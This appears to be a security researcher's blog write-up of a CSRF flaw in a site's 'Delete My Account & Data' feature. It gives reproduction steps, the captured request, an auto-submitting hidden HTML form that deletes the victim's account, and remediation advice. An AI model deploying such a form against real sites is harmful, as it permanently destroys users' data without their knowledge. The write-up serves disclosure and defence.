---
title: "CSRF Account Wipe - Irreversible Data Deletion"
date: 2026-11-15
slug: "privacy"
categories: ["Cross-Site Request Forgery"]
author: "Bhagirath Saxena"
cover:
  image: "cover.png"
  relative: true
description: "CSRF Account Wipe - Irreversible Data Deletion Description Affected URL: https://privacy.pwnedbox.site/ The 'Delete My Account & Data' feature is vulnerable to Cross-Site Request Forgery (CSRF). The..."
summary: "CSRF Account Wipe - Irreversible Data Deletion Description Affected URL: https://privacy.pwnedbox.site/ The 'Delete My Account & Data' feature is vulnerable to Cross-Site Request Forgery (CSRF). The..."
ShowToc: true
TocOpen: false
---
CSRF Account Wipe - Irreversible Data Deletion

## Description
**Affected URL:** [https://privacy.pwnedbox.site/](https://privacy.pwnedbox.site/index.php?action=delete)
The "Delete My Account & Data" feature is vulnerable to Cross-Site Request Forgery (CSRF). The delete request is a simple `POST` that uses only the session cookie (`PHPSESSID`) for authentication. It has no CSRF token, and the server does not check whether the request came from its own site.

Because of this, any malicious website can make a logged-in user's browser send the request and permanently delete their account without their knowledge.

## Steps to Reproduce
1. Log in to https://privacy.pwnedbox.site/ and open **My Account**.
2. Turn on Burp Suite Intercept and click **Delete My Account & Data**.
3. Capture the request: `POST /index.php?action=delete`. It has no CSRF token, only the `PHPSESSID` cookie.
4. Right-click the request and generate a CSRF PoC (or paste it into csrf.krazeplanet.com, using the **https** and **form** options).
5. Save the generated HTML file and host it on an attacker-controlled page.
6. While logged in as the victim, open the attacker's page in the same browser.
7. The form auto-submits and the browser redirects to `index.php?deleted=1`, showing "Your account and all associated data have been permanently deleted."

## POC (Proof of Concept)
**Vulnerable request:**
```
POST /index.php?action=delete HTTP/2
Host: privacy.pwnedbox.site
Cookie: PHPSESSID=<victim_session>
Content-Type: application/x-www-form-urlencoded
Content-Length: 0
Origin: https://privacy.pwnedbox.site
Referer: https://privacy.pwnedbox.site/index.php?action=account
```

**CSRF exploit (auto-submitting form):**
```
<html>
  <body onload="document.forms['csrf-poc'].submit()">
    <form hidden name="csrf-poc" method="POST"
          action="https://privacy.pwnedbox.site/index.php?action=delete">
      <input type="submit" value="Submit">
    </form>
  </body>
</html>
```
![](poc1.png)
![](poc2.png)
![](poc3.png)

## Impact
- An attacker can delete any logged-in user's account by getting them to visit one malicious link or page.
- All user data is permanently lost: orders, saved addresses, and account data. The action cannot be undone.
- It needs no user interaction beyond opening the page, and the attacker needs no credentials.
- Large numbers of users could be attacked at once, for example by sharing the link in emails or posts.

## Remediation
1. **Add an anti-CSRF token.** Generate a unique, random token per session, put it in the delete form, and verify it on the server. Reject the request if it is missing or wrong.
2. **Set the cookie to `SameSite=Lax` or `Strict`**, so it is not sent on cross-site POST requests.
3. **Validate the `Origin` and `Referer` headers** and only accept requests from your own domain.
4. **Re-authenticate for critical actions.** Ask for the password or an OTP before deleting an account.
5. **Add a confirmation step**, such as an email confirmation link, and optionally a grace period to restore the account.
